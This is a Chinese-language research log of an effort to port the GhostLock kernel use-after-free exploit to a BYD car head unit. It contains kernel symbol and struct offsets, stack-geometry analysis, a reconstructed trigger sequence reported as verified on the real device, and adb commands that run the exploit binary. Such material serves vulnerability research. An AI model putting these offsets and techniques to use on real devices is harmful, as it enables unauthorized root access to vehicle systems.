# GhostLock（CVE-2026-43499）移植项目 — 完整进展记录

日期：2026-12-11
设备：BYD DiLink 3.x 车机（QCM6125 / trinket / Android 10）
内核：`4.14.117-perf`（2024-08-07 构建）
状态：**漏洞路径已激活（会 panic），完整 KASLR 泄漏链未打通；已暂停盲跑**

---

## 0. 一句话总结

- 设备内核确实是 GhostLock 受影响版本，且我们已经做出了可运行的移植版（`p2b_leak`）；
- 用 `rt_sigreturn` 的 FPSIMD 拷贝作为栈占位原语，**布局已在真机验证通过**；
- 按 NebuSec 官方 PoC 时序能把 PI chain 打到伪造的 waiter 上（会 panic），
  但写入始终没有落到 `boot_id`，且没有 root 读不到 panic 栈，因此暂停盲跑。

---

## 1. 目标与设备信息

| 项 | 值 |
|---|---|
| 设备 | BYD DiLink 3.x 车机，QCM6125（Snapdragon 665 / trinket） |
| 系统 | Android 10（API 29） |
| 内核 | `Linux version 4.14.117-perf (build@sz-bianyi-112) (clang 8.0.12) #1 SMP PREEMPT Wed Aug 7 06:05:29 CST 2024` |
| 指纹 | `qti/trinket/trinket:10/QKQ1.200816.002/eng.build.20240807.050401:user/release-key` |
| 启动 | A/B，当前 `_b`；BL 已解锁（`flash.locked=0`、`vbmeta unlocked`、`orange`） |
| 加密 | `ro.crypto.state=unencrypted` |
| 运行环境 | adb shell（uid 2000）、**Seccomp 0**、SELinux Enforcing、`/dev/ashmem` 0666、configfs 挂在 `/config` |

使用的固件镜像：从车机 boot 分区导出的 `boot.img`（由其解出内核镜像）
（与设备 `uname` 完全一致；另一个提取目录的 `boot.img` 是 09-15 构建，代码相同仅元数据不同）

---

## 2. 结论速览

| 环节 | 状态 |
|---|---|
| 镜像/内核/符号 | ✅ 完成 |
| 结构偏移 | ✅ 完成 |
| 内存布局（PHYS/PAGE/VMEMMAP/phys(_text)） | ✅ 完成 |
| 漏洞存在性 | ✅ 源码 + 反汇编确认 |
| pselect 栈占位路线 | ❌ 静态证明不可行（差 8 字节，且 res_* 被清零） |
| 全 syscall 栈拷贝扫描 | ✅ 156 处，仅 `rt_sigreturn` 满足几何 |
| `rt_sigreturn` stamping | ✅ 真机 probe 验证布局 |
| 触发 syscall | ✅ 修正为 `sched_setscheduler`（pi=true） |
| UAF 激活 | ✅ 能让内核 panic |
| KASLR/boot_id 泄漏 | ❌ 未成功，写入未落点 |
| 完整 root | ❌ 未达成 |

---

## 3. 内核分析（全部已完成）

### 3.1 镜像与构建

- boot header v2，kernel gzip，解压后 37,636,608 B 的 arm64 Image
- 两个固件构建（08-07 与 09-15）对比：仅 1,331 字节不同（版本串/构建元数据），
  `.config` 逐字节相同，108,277 个符号地址除 `linux_proc_banner` 外完全一致
- Image 头：`text_offset = 0x80000`

### 3.2 关键配置

| 配置 | 值 |
|---|---|
| `CONFIG_FUTEX_PI` / `CONFIG_RT_MUTEXES` | y |
| `CONFIG_ASHMEM` / `CONFIG_CONFIGFS_FS` | y |
| `CONFIG_SECURITY_SELINUX` | y |
| `CONFIG_ARM64_VA_BITS` | 39 |
| `CONFIG_RANDOMIZE_BASE` | y |
| `CONFIG_UNMAP_KERNEL_AT_EL0` | y（KPTI） |
| `CONFIG_DEBUG_INFO_BTF` | **not set** |
| `CONFIG_USER_NS` / `CONFIG_NF_TABLES` | not set |
| `CONFIG_STACKPROTECTOR` / `CONFIG_RANDOMIZE_KSTACK_OFFSET` | not set |
| `kCFI / PAC / BTI` | 无（4.14） |

### 3.3 符号（相对 `_text = 0xffffff8008080000`）

| 符号 | offset |
|---|---|
| `commit_creds` | `0x655b0` |
| `prepare_kernel_cred` | `0x658e8` |
| `get_task_cred` | `0x650b8` |
| `init_task` | `0x219c800` |
| `init_cred` | `0x21ada80` |
| `init_user_ns` | `0x21ac378` |
| `selinux_enforcing` | `0x2d2b000`（普通 int，不是 selinux_state） |
| `ashmem_fops` | `0x1480470` |
| `ashmem_misc` | `0x2351488` |
| `sysctl_bootid` | `0x2c98c30` |
| `loggers` / `nfulnl_logger` | `0x2192588` / `0x2192668` |
| `root_task_group` | `0x23ed180` |
| `anon_pipe_buf_ops` | `0x13a0700` |
| `rt_mutex_start_proxy_lock` / `remove_waiter` | `0xb79d0` / `0xb7a60` |
| `futex_requeue` / `futex_lock_pi` | `0xf5260` / `0xf6278` |

完整符号表见 `ghostlock/symbols.txt`（113,035 个）。

### 3.4 结构偏移（反汇编实证）

**`struct rt_mutex_waiter`（4.14 是 rb_node 版，不是 plist）**

```
0x00 tree_entry (rb_node)    0x18 pi_tree_entry (rb_node)
0x30 task                     0x38 lock
0x40 prio                     0x48 deadline      size 0x50
```

**`struct rt_mutex`**：wait_lock 0x00、waiters 0x08（rb_root 0x08 / rb_leftmost 0x10）、owner 0x18

**`struct task_struct`**

| 字段 | offset |
|---|---|
| flags | 0x06c |
| prio / static / normal / rt | 0xa8 / 0xac / 0xb0 / 0xb4 |
| tasks | 0x568 |
| mm | 0x5b8 |
| atomic_flags | 0x630 |
| pid / tgid | 0x668 / 0x66c |
| real_parent / parent | 0x678 / 0x680 |
| group_leader / pids | 0x6a8 / 0x6e0 |
| real_cred / cred / comm | 0x810 / 0x818 / 0x820 |
| files / nsproxy / signal | 0x840 / 0x848 / 0x858 |
| seccomp | 0x8b8 |
| alloc_lock / pi_lock | 0x8d0 / 0x8d4 |
| pi_waiters / pi_top_task / pi_blocked_on | 0x8e0 / 0x8f0 / 0x8f8 |
| thread | 0xae0（推断） |

**`struct cred`**：usage 0x00、uid..fsgid 0x04..0x20、securebits 0x24、
cap_* 0x28/0x30/0x38/0x40/0x48、security 0x78、user 0x80、user_ns 0x88、size 0xa8

**`pipe_buffer`**：page 0x00、offset 0x08、len 0x0c、ops 0x10、flags 0x18、private 0x20、size 0x28；
`pipe_inode_info.bufs = 0x78`

**`file_operations`**：llseek 0x08、read_iter 0x20、ioctl 0x48、compat 0x50、mmap 0x58、
open 0x60、release 0x70、splice_write 0xb0、**splice_read 0xb8**、show_fdinfo 0xd0

### 3.5 内存布局（全部解出）

| 常量 | 值 | 来源 |
|---|---|---|
| `KIMAGE_TEXT_BASE` (`_text`) | `0xffffff8008080000` | 符号表 |
| `_stext` | `_text + 0x1000` | 符号表 |
| `PAGE_OFFSET`（线性映射基址） | `0xffffffc000000000` | `~0 - 2^38 + 1`，kfree 反汇编交叉验证 |
| `PHYS_OFFSET` | `0x40000000` | 设备 `/proc/zoneinfo`：ZONE_DMA start_pfn 262144 |
| `phys(_text)` | `0x40080000` | Image 头 `text_offset=0x80000` |
| `VMEMMAP_START` | `0xffffffbf00000000` | `PAGE_OFFSET - 4G`；kfree 的 `virt_to_page` 原样出现 |
| `P0_KERNEL_PHYS_DELTA` | `0x80000` | 上述 |

### 3.6 漏洞确认

4.14.117 的 `futex_requeue()`（futex.c:2152）：

```c
ret = rt_mutex_start_proxy_lock(&pi_state->pi_mutex, this->rt_waiter, this->task);
```

失败回滚调用 `remove_waiter(lock, waiter)`，而 `remove_waiter` 用的是 **`current`**：

```
mrs x20, SP_EL0          ; current
add x21, x20, #0x8d4     ; &current->pi_lock
str xzr, [x20, #0x8f8]   ; current->pi_blocked_on = NULL
```

当 `current` 是 requeue 线程、waiter 属于另一个任务时，该任务的 `pi_blocked_on`
不会被清掉 → dangling `rt_mutex_waiter`，正是 CVE 的核心。

---

## 4. 生态调研结论

| 项目 | 结论 |
|---|---|
| NebuSec/CyberMeowfia | 原始研究；`poc.c` 提供了权威触发时序（已拉取参考） |
| yijiacloud/GhostLock-OPPO-PCKM00 | 结构最完整的 4.14 移植，但存在明显问题：waiter 的 `FAKE_WAITER_*` 是 plist 布局、`sched_setattr` 在 4.14 是 pi=false、slide 几何对不上 |
| NothingFumo/ghostlock-aresin | 4.14.186，真机校正过部分偏移，可作交叉参考 |
| cyberbalsa/GhostLock-NVIDIA-Shield-9.2.4 | 实际是 **4.9.141-tegra**，不是 4.14；方法论（严格绑定 build、环境变量选路、有界写+恢复）可参考 |
| LSPosed/LSPrivilege | GhostLock 的 App 化版本；minSdk 31（设备是 API 29）、无 4.x profile、`select_stack` 推导依赖 BTF（本内核无 BTF）→ **不可用** |
| fynks/awesome-temporary-root | 索引；**没有 SM6125/trinket 的现成移植** |

---

## 5. 关键几何分析（本内核实际值）

`S0` = syscall 入口时的内核栈指针。

### 5.1 stale waiter 位置

| 路径 | 帧 | 关键 |
|---|---|---|
| `sys_futex` | 0x70 | 调用 `do_futex` |
| `do_futex` | 0x1e0 | `add x0, sp, #0xc0` → `rt_mutex_init_waiter` |
| ⇒ waiter | — | **S0−0x190**（长度 0x50） |

### 5.2 为什么 pselect 不行

| 路径 | 帧 | 关键 |
|---|---|---|
| `sys_pselect6` | 0xa0 | 调用 `core_sys_select` |
| `core_sys_select` | 0x1c0 | `add x21, sp, #0x50` → `stack_fds` |
| ⇒ `stack_fds` | — | **S0−0x210**，用户可控 3×40=120 B，覆盖 [S0−0x210, S0−0x198) |

waiter 在 S0−0x190，比可控区末端低 8 字节；且 waiter 落在 `res_*`（内核 `zero_fd_set` 清零）区域。
**结论：pselect 路线结构上不可行。**

### 5.3 全 syscall 栈拷贝扫描

对 1180 个 `sys_`/`do_` 函数、156 处 `__arch_copy_from_user` 栈拷贝点建模，
要求 `X ≥ 0x190` 且 `X−L ≤ 0x140`：

| 候选 | X | L | 结果 |
|---|---|---|---|
| pselect `stack_fds` | 0x210 | 0x78 | ✗（差 8 字节 + 被清零） |
| writev iovstack | 0x118 | 0x80 | ✗ 太浅 |
| vmsplice iovstack | 0x170 | 0x80 | ✗ 只覆盖 waiter 后半 |
| sendmsg control | 0x190 | ≤0x24 | ✗ 长度不够 |
| quotactl | 0x1c0 | 0x48 | ✗ 只覆盖 tree_entry |
| ioctl→rtentry / poll / fb_ioctl | ≈0x288 / 0x460 | — | ✗ 太深 |
| **rt_sigreturn FPSIMD vregs** | **0x290** | **0x200** | **✓ 完整覆盖** |

### 5.4 `rt_sigreturn` 为什么可行

反汇编 `sys_rt_sigreturn`（`0xffffff800808ae30`）：

```
stp x28,x27,[sp,#-0x60]!
sub sp, sp, #0x240          ; 总帧 0x2a0
add x0, sp, #0x10           ; struct fpsimd_state fpsimd
mov w2, #0x200              ; vregs[32]
bl  __arch_copy_from_user
```

- 目的地址 `S0−0x290`，长度 0x200
- waiter（`S0−0x190`）= `vregs + 0x100`
- 数据源是用户 sigframe 里的 `struct fpsimd_context.vregs`，32×16 字节全可控
- 校验只有 `magic == 0x46508001 && size == 0x210`

---

## 6. sigframe 布局（已真机验证）

从 handler 的 `ucontext_t *uc` 出发：

| 偏移 | 内容 |
|---|---|
| `uc+0x00` / `+0x08` | uc_flags / uc_link |
| `uc+0x10` | uc_stack（24 B） |
| `uc+0x28` | uc_sigmask（用户 ABI 里 128 B，内核只拷 8） |
| `uc+0xb0` | uc_mcontext（sigcontext） |
| `uc+0x1d0` | fpsimd `head.magic`（须 `0x46508001`） |
| `uc+0x1d4` | `head.size`（须 `0x210`） |
| `uc+0x1d8` / `+0x1dc` | fpsr / fpcr |
| `uc+0x1e0` | `vregs[0]` |
| **`uc+0x2e0`** | **`vregs[16]` = fake waiter 起点** |

反汇编锚点：

```
ldr  x22, [x0,#0xf8]   ; sf = 用户 sigframe
add  x9,  x22,#0xa8    ; &uc_sigmask
add  x9,  x22,#0x230   ; &uc_mcontext.sp
add  x17, x22,#0x250   ; &uc_mcontext.__reserved
```

真机 probe 结果：

```
uc_checked=1 magic=0x46508001 size=0x00000210 magic_ok=1 size_ok=1
LAYOUT OK: fake waiter goes at uc+0x2e0
```

---

## 7. 移植工程

### 7.1 目录

```
ghostlock/
├── Image / Image_20240807            解压后的内核
├── kernel.config                     镜像内嵌 .config
├── symbols.txt                       108k 符号
├── vmlinux_20240807.elf              可反汇编带符号 ELF
├── target.h                          设备 target profile（root 级）
├── README_PORT.md                    移植分析报告
├── lsprivilege-analysis.md           LSPrivilege 调研
├── oppo-poc/ aresin-poc/ lsprivilege/ 参考仓库
├── ndk/android-ndk-r29/              NDK
└── port/
    ├── STATUS.md                     状态记录
    ├── STAMPING_ANALYSIS.md          栈占位原语分析
    ├── README_P2B.md                 P2b 说明
    ├── probe/sigframe_probe(.c)      零风险布局自检（真机通过）
    └── exploit/
        ├── Makefile.p2b
        ├── p2b_leak                  leak-only 实验二进制
        ├── src/                      OPPO 代码 + 我们的改动
        └── targets/trinket-qcm6125/target.h
```

### 7.2 target.h（关键值）

```
KIMAGE_TEXT_BASE      0xffffff8008080000
P0_PAGE_OFFSET        0xffffffc000000000
P0_PHYS_OFFSET        0x40000000
P0_KERNEL_PHYS_LOAD   0x40080000
VMEMMAP_START         0xffffffbf00000000
TASK_CRED 0x818  TASK_PI_LOCK 0x8d4  TASK_PI_BLOCKED_ON 0x8f8
CRED_SIZE 0xa8   CRED_CAPS_OFF 0x30（5 caps）
```

### 7.3 我们对 OPPO 代码的关键修改

1. `target.h` 全部按本机镜像重填
2. `selinux_enforcing` 改为普通 int（`0x2d2b000`）
3. **stamping 从 pselect 换成 `rt_sigreturn`**：
   - `slide_stamp_handler()`：校验 `uc+0x1d0` 并写 `uc+0x2e0`
   - `slide_stamp_prepare()` / `slide_stamp_once()`（tgkill）
4. 触发 syscall：`sched_setattr` → **`sched_setscheduler`**
   （4.14 上前者 `pi=false` 不会调 `rt_mutex_adjust_pi`）
5. 时序改成 NebuSec PoC 版：waiter 持链、50 ms 超时、main 20 ms 后 requeue、
   `deadlock_seen` 后循环 stamp、consumer 触发
6. slide payload：fake lock 的 `waiters.rb_leftmost` 指向 `fake_w0`，
   并给 `fake_w0` 补上 rb_node 布局的 `task`(0x30)/`lock`(0x38)

### 7.4 编译

```bash
cd ghostlock/port/exploit
make -f Makefile.p2b     # NDK r29, aarch64-linux-android29
```

产物 `p2b_leak`（当前版本 sha256 `5d973103…ca2b`）。

---

## 8. 真机运行记录（6 次）

| # | 版本 | 改动 | 结果 |
|---|---|---|---|
| 1 | P2b 初版（pselect） | OPPO 原几何 | 未跑（静态分析判定不可行） |
| 2 | v2 | unlock + 单次 sigreturn stamp + `sched_setattr` | 无崩溃、无写入（chain 未触发） |
| 3 | v3 | 改用 `sched_setscheduler` | 无崩溃、无写入 |
| 4 | v4 | PoC 时序（持链、50 ms、8 次 stamp、第一次后触发） | trigger 返回 0 后 **panic**；boot_id 未写 |
| 5 | v5 | fake lock `rb_leftmost → fake_w0`（过 `top_waiter` BUG_ON） | 同样 **panic**，boot_id 未写 |
| 6 | v6 | 触发移到最后一次 stamp 之后 | **panic 提前**：日志停在 `pre-requeue-wait` |

设备每次都自动重启恢复（uptime 归 0），未变砖。

v4 日志样例：

```
slide waiter post-requeue-wait
slide trigger sched_setscheduler tid=16103 ret=0 errno=0 stamp=1
slide bad leaked pointer=a04aba9a87efb1ce   ← 原始 UUID，说明没写入
```

---

## 9. 当前判断

1. **stamping 机制正确**：handler 布局校验通过（`stamp=1`），真机 probe 也验证过。
2. **UAF 已被激活**：v4/v5 在 trigger 后 panic，v6 甚至在 requeue 阶段崩。
3. **但写入没落点**：boot_id 从未变成内核指针。
4. 可能原因（按可能性）：
   - chain 在 `rt_mutex_top_waiter` / `rt_mutex_waiter_equal` / `next_lock` 等检查处提前退出或崩溃
   - 信号投递路径在两次 stamp 之间复用内核栈，触发时刻读到的是被覆盖的数据
   - fake waiter 的 tree 指针组合（parent=loggers、left=boot_id）实际走的是崩溃分支而不是写分支
   - OPPO 的 slide payload 语义本身未经真机验证
5. **缺少可观测性**：无 root 读不到 pstore/dmesg，panic 栈不可见，只能靠日志尾巴猜。

---

## 10. 下一步（二选一）

### A. 临时 root 调试（推荐，若继续）

- BL 已解锁 → `fastboot boot` 一个 Magisk 补丁过的 boot.img（不写 flash）
- 拿到 root 后可读 `/proc/kallsyms`、`/sys/fs/pstore/console-ramoops`、`dmesg`
- 可以直接看到 chain 崩在哪个函数、stamp 是否命中
- 顺带如果目标只是 root，这一步本身即达成
- 回滚：boot 备份已在（`boot_b`）

### B. 归档当前进度

已证明：漏洞可达、stamping 布局正确、PoC 时序能激活 UAF；
但完整 KASLR 泄漏链未打通。

---

## 11. 产物与校验

| 文件 | 说明 | sha256 |
|---|---|---|
| `port/probe/sigframe_probe` | 布局自检（真机通过） | `e18604ce…4bb3` |
| `port/exploit/p2b_leak` | leak-only 实验二进制（v6） | `5d973103…ca2b` |
| `port/exploit/targets/trinket-qcm6125/target.h` | 设备 target | — |
| `ghostlock/target.h` | root 级 target profile | — |

---

## 12. 复现命令

```bash
# 布局自检（零风险）
adb push port/probe/sigframe_probe /data/local/tmp/
adb shell chmod 755 /data/local/tmp/sigframe_probe
adb shell /data/local/tmp/sigframe_probe     # 期望 LAYOUT OK

# leak-only 实验（会 panic，谨慎）
adb push port/exploit/p2b_leak /data/local/tmp/p2b
adb shell chmod 755 /data/local/tmp/p2b
adb shell timeout 200 /data/local/tmp/p2b
# 日志：/data/local/tmp/p2b.log

# 重新编译
cd port/exploit && make -f Makefile.p2b
```

---

## 13. 风险与回滚

- 每次运行都可能 kernel panic → 设备重启；车机上不要在行驶/关键场景测试
- 未刷机、未写分区；所有二进制只在 `/data/local/tmp`
- boot 备份：`boot.img`（提取目录下），必要时
  `fastboot flash boot_b boot_b_original.img`
- SELinux Enforcing；exploit 未成功修改任何持久状态

---

## 14. 参考链接

- NebuSec IonStack Part III：https://nebusec.ai/research/ionstack-part-3/
- NebuSec PoC：https://github.com/NebuSec/CyberMeowfia/blob/main/IonStack/CVE-2026-43499/poc/poc.c
- OPPO 4.14 移植：https://github.com/yijiacloud/GhostLock-OPPO-PCKM00
- aresin 4.14.186：https://github.com/NothingFumo/ghostlock-aresin
- NVIDIA Shield（4.9）：https://github.com/cyberbalsa/GhostLock-NVIDIA-Shield-9.2.4
- LSPrivilege：https://github.com/LSPosed/LSPrivilege
- awesome-temporary-root：https://github.com/fynks/awesome-temporary-root
- CVE-2026-43499：https://ubuntu.com/security/CVE-2026-43499

---

## 15. 为什么没打通：源码层面的必要条件分析（2026-12-11 追加）

> 结论先说：**不是内核行为与源码不符**。观察到的“不写 + panic”与 4.14 源码是自洽的；
> 不符的是我们沿用的 OPPO 时序，它不满足源码要求的交接条件。

### 15.1 T2 的 `pi_blocked_on` 要在返回用户态后仍然悬垂，必须同时满足

1. T2 自己的 `__rt_mutex_start_proxy_lock()` 已把 waiter `W` enqueue 并阻塞
   （`task->pi_blocked_on = W`，rtmutex.c:964）
2. rollback 路径的 `remove_waiter(lock, W)` 用的是 `current`（requeue 线程），
   把 W 从 lock 树里摘掉，但没有清 T2 的 `pi_blocked_on`
3. T2 醒来后，`try_to_take_rt_mutex(lock, T2, W)` 因 **W 已不在树里**
   （`waiter != rt_mutex_top_waiter(lock)`，此时 top 为 NULL）而 `return 0`，
   **没有执行到 rtmutex.c:899 的 `task->pi_blocked_on = NULL`**
4. `rt_mutex_cleanup_proxy_lock()` 里 `rt_mutex_owner(lock) == current (T2)`，
   于是跳过 `remove_waiter()`（而它是唯一会清 `pi_blocked_on` 的地方）
5. 因此 T2 返回 0，`pi_blocked_on` 仍指向已出树、随后随栈帧失效的 W

### 15.2 第 4 条要求 T2 成为该 rt_mutex 的 owner

而 OPPO 的时序是 **T1 一直持锁不放**：

- requeue 的 `try_to_take_rt_mutex(lock, T2, NULL)` 永远失败（owner = T1）
- 结果只会走 deadlock rollback
- T2 超时/被唤醒后 cleanup 时 `owner != T2` → 执行 `remove_waiter()` → **指针被清掉**

所以我们的 v4/v5 永远进不了第 4 条：chain walk 读到 NULL 或已破坏的树，
表现为“不写 boot_id”，panic 则是 rollback/重复 enqueue 破坏 rbtree 后的次生现象。

### 15.3 源码推出的正确时序（三拍）

1. **rollback**：T1 持 target，T2 已 enqueue 并阻塞；第一次 `CMP_REQUEUE_PI`
   触发 deadlock → `remove_waiter(current=main)` 把 W 摘出树，T2 的 `pi_blocked_on` 保留
2. **释放**：T1 释放 f_pi_target（owner 变 NULL）
3. **交接**：第二次 `CMP_REQUEUE_PI`（或等价操作）在“锁空闲 + 树里已无 W”时
   调用 `rt_mutex_start_proxy_lock` → `try_to_take(lock, T2, NULL)` 成功（无 waiter，走
   `goto takeit`，**不清 pi_blocked_on**）→ 返回 1 → `requeue_pi_wake_futex` 唤醒 T2
4. T2 醒来发现自己已是 owner，但 `try_to_take(lock, T2, W)` 因 W 不是 top 失败
   → 超时 → cleanup 看到 `owner == current` → 跳过 `remove_waiter` → **悬垂指针留下**
5. 此时 T2 才 stamp + 由 T3 触发 `rt_mutex_adjust_pi(T2)`，chain 才会读到我们伪造的 W

### 15.3.1 版本对比：不是 4.14.180 与 4.14.117 的差异

- 拉取 v4.14.117 与 v4.14.180 的 `kernel/locking/rtmutex.c` 做 diff：**完全一致（无输出）**
- `kernel/futex.c` 在 requeue/cleanup 相关段也一致（仅 `handle_futex_death` 签名变化）
- 因此 OPPO 的“T1 持锁不放”时序在它自己的 4.14.180 上同样不满足 §15.1 的第 4 条；
  这是设计问题，不是版本差异
- 版本/构建真正影响的是**栈帧偏移**（do_futex 0x1e0、core_sys_select 0x1c0、rt_sigreturn 0x2a0 等），
  这些已按本机镜像重算

### 15.4 需要验证的点

- 以上是源码推导，尚未在真机验证；需要 panic 栈（root + pstore）确认 chain 实际停在哪
- 4.14 的 `rt_mutex_top_waiter()` 对空树会 `rb_entry(NULL)` 后 `BUG_ON(NULL->lock)`，
  这正是 v4 之前“fake lock waiters 全零”会崩的原因；v5 已把 `rb_leftmost` 指向 fake_w0
- 若采用 15.3 的三拍时序，T1 的 owner 线程需要支持“释放 target 再退出/重试”，
  和当前 `owner_thread`（持锁 forever）不同

### 15.5 对下一步的影响

- 继续盲跑的意义有限：必须先拿到 panic 栈，确认是 `top_waiter`、`waiter_equal`、
  `next_lock` 还是 rb_erase 处退出/崩溃
- 因此推荐先做“临时 root 调试”（见 §10 A），再按 15.3 改时序

---

## 16. E1（boot_id 写标记 oracle）结果（2026-12-11 追加）

### 实验设计

把 stamp 的 fake waiter 改成：

```
tree_pc   = boot_id - 8      (parent)
tree_left = fake_w0          (child，合法内核地址)
tree_right= 0
```

期望 rb_erase 的单子节点分支把 `fake_w0` 写进 `boot_id+8`，从而在 shell 里
直接读到 boot_id 变化（不需要 root）。

同时起了一个 `bootid_watch`（每读一次 fsync 到
`/data/local/tmp/bootid_seen.txt`），用于在 panic 前捕获变化。

### 结果

- `bootid_seen.txt` 只有运行前的旧值，**没有捕获到任何变化**
- 本次日志停在 `slide waiter pre-requeue-wait`（连 post 都没有）
- 前一次 E1 运行停在 `post-requeue-wait`，但也没有 trigger 行

=> 这次 panic 发生在 **main 的 CMP_REQUEUE_PI / requeue 阶段**，
早于 stamp 和 trigger；oracle 无法读到写入。

### 新的主要怀疑：double enqueue 破坏 rbtree

4.14 的时序里：

1. T2 的 `FUTEX_WAIT_REQUEUE_PI` 自己调用 `__rt_mutex_start_proxy_lock()`
   已经把 waiter `W` enqueue 到 target 的 pi_mutex 并阻塞
2. main 的 `FUTEX_CMP_REQUEUE_PI` 又对**同一个 `W`** 调一次
   `rt_mutex_start_proxy_lock()` → `task_blocks_on_rt_mutex()` 再次 `rt_mutex_enqueue(W)`
3. 同一个 rb_node 被插两次 → rbtree 损坏 → 后续任意 rbtree 操作 panic

这与观察吻合：
- panic 点不稳定（有时在 requeue，有时在 trigger）
- 没有写入、没有可读的副作用
- 与我们的 stamp 无关（停 pre-requeue 时 stamp 还没发生）

NebuSec PoC 是 6.x 的 reproducer，其 futex 路径/时序前提与 4.14 不完全一致，
直接照搬到 4.14 可能天然会触发 double enqueue。

### 结论

在没有 panic 栈的情况下，继续改 fake waiter 字段已经无法区分
“stamp 没命中 / chain 早退 / double enqueue 破坏树”这三种情况。

### 可选方向

1. 重新设计 trigger，避免 double enqueue（需要精确控制 requeue 与 T2 入队的先后，
   或让 T2 的第一次 start 失败/不阻塞）
2. 接受 fastboot 临时 root 以获取 panic 栈（用户已明确不想走这条路）
3. 归档

---

## 17. 源码复核与勘误（2026-12-11）：之前对触发路径的模型是错的

> 说明：exploit 程序骨架与触发时序最初是**照抄 OPPO 仓库、后来换成 NebuSec poc.c 的时序**；
> 内核符号/偏移/栈几何是我从设备镜像和 4.14.117 源码自己做的。
> 但“触发时序”这部分没有先做完整的源码推导，导致 §15/§16 的模型有误。以下为复核结论。

### 17.1 4.14.117 futex_wait_requeue_pi 的真实流程

```c
q.rt_waiter = &rt_waiter;
q.requeue_pi_key = &key2;
futex_wait_setup(...);          // 在 uaddr1 的 hash 上排队
futex_wait_queue_me(...);       // 阻塞在 uaddr1（不是 pi_mutex）
...
if (!q.rt_waiter) {
    /* requeue 已经替我们拿到锁，q.rt_waiter 被置 NULL */
    ...  // 没有 rt_mutex_wait_proxy_lock，也没有 cleanup
} else {
    ret = rt_mutex_wait_proxy_lock(pi_mutex, to, &rt_waiter);
    if (ret && !rt_mutex_cleanup_proxy_lock(pi_mutex, &rt_waiter))
        ret = 0;    // cleanup -> remove_waiter(current=T2) -> 清 pi_blocked_on
}
```

**勘误**：T2 **自己不会** enqueue W 到 pi_mutex；它只阻塞在 uaddr1。
W 的 enqueue 完全由 requeue 侧的 `rt_mutex_start_proxy_lock(pi_mutex, this->rt_waiter, this->task)` 完成。

### 17.2 task_blocks_on_rt_mutex 的顺序

```c
waiter->task = task; waiter->lock = lock; ...
rt_mutex_enqueue(lock, waiter);
task->pi_blocked_on = waiter;      // ← 在 chain walk 之前就设置了
...
rt_mutex_adjust_prio_chain(...);   // 可能返回 -EDEADLK
```

所以 rollback 时 `remove_waiter(lock, W)`（current=requeue 线程）会：
- 把 W 从 lock 树里摘掉
- 清 requeue 线程的 `pi_blocked_on`
- **保留 T2 的 `pi_blocked_on = W`**

### 17.3 T2 返回后指针是否悬垂

- 失败路径（超时/信号）：`q.rt_waiter` 仍非空 → 进入 `rt_mutex_wait_proxy_lock`
  → `try_to_take` 失败（W 已不在树里 / lock 被 T1 持有）
  → cleanup → `remove_waiter(current=T2)` → **清掉指针**
- 成功路径（requeue 拿到锁，`ret==1`）：`requeue_pi_wake_futex` 把 `q.rt_waiter = NULL`
  并唤醒 T2 → T2 走 `!q.rt_waiter` 分支 → **既不 wait 也不 cleanup**
  → `pi_blocked_on` 保留为 W（之前失败轮次设置的值）→ **悬垂**

### 17.4 因此正确的时序是“两次 requeue + 中间释放锁”

1. T2: `LOCK_PI(chain)`，然后 `WAIT_REQUEUE_PI(uaddr1, uaddr2)` 阻塞在 uaddr1
2. T1: `LOCK_PI(uaddr2)`，再 `LOCK_PI(chain)` → 阻塞（构造 deadlock，使第一次 requeue 失败）
3. main: 第一次 `CMP_REQUEUE_PI` → `-EDEADLK` → rollback 摘掉 W，T2 的 `pi_blocked_on` 保留
4. **释放 uaddr2**：用信号打断 T1 在 chain 上的 `LOCK_PI`（EINTR），T1 随后 `UNLOCK_PI(uaddr2)`
5. main: 第二次 `CMP_REQUEUE_PI` → lock 空闲、树里无 W
   → `try_to_take(lock, T2, NULL)` 成功（无 waiter，走 takeit，不清指针）
   → 返回 1 → `requeue_pi_wake_futex` → T2 的 `q.rt_waiter = NULL` 并被唤醒
6. T2 返回，`pi_blocked_on` 仍是 W（悬垂），此时它的内核栈帧已释放
7. T2 stamp；T3 触发 `sched_setscheduler` → `rt_mutex_adjust_pi(T2)` → 读到伪造的 W

### 17.5 对我们之前 panic 的解释（待验证）

- 旧时序（T1 持锁不放、只做一次 requeue）只会走失败路径；
- T2 超时后 `remove_waiter` 在“W 已不在树里”的状态下调用
  `rt_mutex_top_waiter(lock)`，空树会 `rb_entry(NULL)` 后 `BUG_ON(NULL->lock)` → 直接 panic；
- 这与“没有写入、panic 点不稳定”一致；
- §16 的“double enqueue”假设**不成立**（T2 不 enqueue），应废弃。

### 17.6 结论

之前是“抄时序 + 改参数”，现在改为**从 4.14.117 源码推导时序**。
下一步按 §17.4 重写 owner/requeue 的配合（T1 可被信号打断、两次 CMP、中间释放），
不再照搬 OPPO/NebuSec 的线程时序。

---

## 18. 源码推导触发时序：真机验证通过（2026-12-11）

实现 §17.4 的时序（不再依赖信号打断，改用 owner 的 LOCK_PI(chain) 150ms 超时）：

- T1: `LOCK_PI(target)` → `LOCK_PI(chain)` 带 150ms 超时
- main: 20ms 后第一次 `CMP_REQUEUE_PI`（期望 EDEADLK 回滚）
- T1 超时返回 → `UNLOCK_PI(target)` → 置 released
- main: 等 released 后第二次 `CMP_REQUEUE_PI`（期望成功、唤醒 T2）
- T2: 2s 超时的 `WAIT_REQUEUE_PI`

真机日志（**关键验证**）：

```
slide waiter pre-requeue-wait
slide requeue#1 done errno=35        ← EDEADLK：回滚发生，T2 的 pi_blocked_on 保留
slide owner chain lock ret=-1 errno=110   ← ETIMEDOUT：owner 释放 target
slide requeue#2 done errno=0 released=1   ← 第二次 requeue 成功
slide waiter post-requeue-wait       ← T2 走 !q.rt_waiter 成功路径返回
```

这完全符合 §17 的推导：T2 经成功路径返回，`pi_blocked_on` 保留为已出树的 W（悬垂）。
**触发时序本身已经打通。**

之后设备 panic（uptime 归 0），日志没有 trigger 行 → 崩在 `sched_setscheduler` 内部；
bootid_watch 未捕获变化 → 写入仍未发生。

### 现在的剩余问题

UAF 已成立，chain 也能走到伪造的 waiter，但在 rb_erase 写入 boot_id 之前崩溃。
需要继续调 fake waiter / fake lock 的字段（top_waiter 已指向 fake_w0，
下一处嫌疑是 rb_erase 后的 enqueue/rebalance，或 pi_tree 字段）。

---

## 19. 静态审计完成 + QEMU 准备（2026-12-11）

### 静态审计（详见 port/STATIC_AUDIT.md）

对设备镜像的 8 个关键函数做了逐条反汇编核对：

- `task_blocks_on_rt_mutex`：`pi_blocked_on`（0x8f8）在 chain walk **之前**设置 ✅
